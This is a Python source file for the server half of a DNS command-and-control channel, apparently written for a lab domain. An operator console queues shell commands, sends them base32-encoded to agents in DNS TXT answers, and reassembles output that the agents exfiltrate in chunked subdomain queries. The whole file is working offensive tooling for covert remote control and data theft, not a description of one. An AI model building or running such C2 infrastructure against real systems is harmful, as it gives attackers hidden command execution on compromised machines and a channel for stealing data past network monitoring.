# ---------- C2_DNS server Side ----------

from prompt_toolkit import PromptSession
from prompt_toolkit.patch_stdout import patch_stdout

import base64, socketserver, threading, sys, time
from dnslib import DNSRecord, QTYPE, RR, TXT, RCODE, DNSHeader

C2_DOMAIN = "c2lab.local."        # Own Domain that has NS Server
LISTEN_IP = "0.0.0.0"
LISTEN_PORT = 5376

# Current Command to send to agents
current_cmd = ""
# Long Outputs from Agent send it as a collection of parts Chunks
buffers = {}          # {agent_id: [chunk0, chunk1, ...] }

def console():
    global current_cmd
    session = PromptSession()

    while True:
        with patch_stdout():
            cmd = session.prompt("CMD> ").strip()
            if cmd:
                current_cmd = base64.b32encode(cmd.encode()).decode()
                print(f"[+] Command queued for agents ({len(current_cmd)} base32 chars)")

# def console():
#     global current_cmd
#     while True:
#         cmd = input("CMD> ").strip()
#         if cmd:
#             current_cmd = base64.b32encode(cmd.encode()).decode()
#             print(f"[+] Command queued for agents ({len(current_cmd)} base32 chars)")

class DNSHandler(socketserver.BaseRequestHandler):
    def handle(self):
        global current_cmd
        data, sock = self.request
        req = DNSRecord.parse(data)
        qname = str(req.q.qname)
        qtype = QTYPE[req.q.qtype]

        reply = DNSRecord(DNSHeader(id=req.header.id, qr=1, aa=1, ra=0), q=req.q)

        # ------------ Path of get Output ------------
        if qname.endswith(".out." + C2_DOMAIN):
            # <chunk>.<agent>.out.c2lab.local.
            labels = qname.split(".")
            chunk   = labels[0]
            agentid = labels[1]
            if chunk == "done":
                blob = "".join(buffers.get(agentid, []))
                try:
                    sys.stdout.write(f"\n[<] OUTPUT from {agentid}\n")
                    sys.stdout.write(base64.b32decode(blob).decode(errors="ignore") + "\n")
                except Exception as e:
                    print("[-] decode error:", e)
                buffers.pop(agentid, None)
            else:
                buffers.setdefault(agentid, []).append(chunk)
            # Response NXDOMAIN (rcode 3)
            reply.header.rcode = RCODE.NXDOMAIN

        # ------------Path of send Command ------------
        elif qname.endswith(".cmd." + C2_DOMAIN):
            agentid = qname.split(".")[0]
            if current_cmd:
                rr = RR(rname=req.q.qname, rtype=QTYPE.TXT, rclass=1,
                        ttl=30, rdata=TXT(current_cmd))
                reply.add_answer(rr)
                print(f"[>] Sent command to {agentid}")
                current_cmd = ""           # One time usage
            else:
                # Response NXDOMAIN without answer
                reply.header.rcode = RCODE.NXDOMAIN
        else:
            # Reject other requests
            reply.header.rcode = RCODE.NXDOMAIN

        sock.sendto(reply.pack(), self.client_address)

if __name__ == "__main__":
    threading.Thread(target=console, daemon=True).start()
    with socketserver.UDPServer((LISTEN_IP, LISTEN_PORT), DNSHandler) as srv:
        print(f"[*] DNS C2 listening on {LISTEN_IP}:{LISTEN_PORT} for {C2_DOMAIN}")
        srv.serve_forever()
